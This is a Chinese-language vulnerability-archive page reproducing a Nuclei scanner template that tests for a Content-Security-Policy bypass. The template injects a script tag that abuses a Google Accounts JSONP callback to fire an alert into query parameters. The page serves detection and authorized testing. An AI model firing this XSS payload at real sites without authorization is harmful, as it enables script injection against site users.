---
title: 'google-accounts-csp-bypass: Content-Security-Policy Bypass - Google Accounts'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google-accounts
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-accounts-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Fsjjb9Iart0GPkn82VG_J4StFbAxZepBaUhYE9ExEYLCE5VNUH-3GZeW_C8pyhdzupk84b6YqDL2S9wrVlEN6tYbK7Z-UxOIyyOggBubvZx_BReFOKmLmY0
references:
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://www.ghostlulz.com/blog/content-security-policy-csp-bypasses
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/renniepak/CSPBypass
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.humansecurity.com/tech-engineering-blog/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp/
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# google-accounts-csp-bypass: Content-Security-Policy Bypass - Google Accounts

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Fsjjb9Iart0GPkn82VG_J4StFbAxZepBaUhYE9ExEYLCE5VNUH-3GZeW_C8pyhdzupk84b6YqDL2S9wrVlEN6tYbK7Z-UxOIyyOggBubvZx_BReFOKmLmY0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google-accounts
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-accounts-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Accounts
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-accounts,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_accounts_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_accounts_csp_xss == true"
# digest: 490a004630440220730c2eac1504c609e1ebc31b3144b8745de67fb39ee49118a12655c36e4bdd62022079a74a9052aea402bbcdd2c48ff65c9eca5d687c97b3f055477638f8c63a1d58:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-accounts-csp-bypass-content-security-policy-bypass-google-accounts.yaml`](../../pocs/2025/2025_google-accounts-csp-bypass-content-security-policy-bypass-google-accounts.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-accounts-csp-bypass.yaml
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://www.ghostlulz.com/blog/content-security-policy-csp-bypasses
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/renniepak/CSPBypass
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.humansecurity.com/tech-engineering-blog/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp/
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
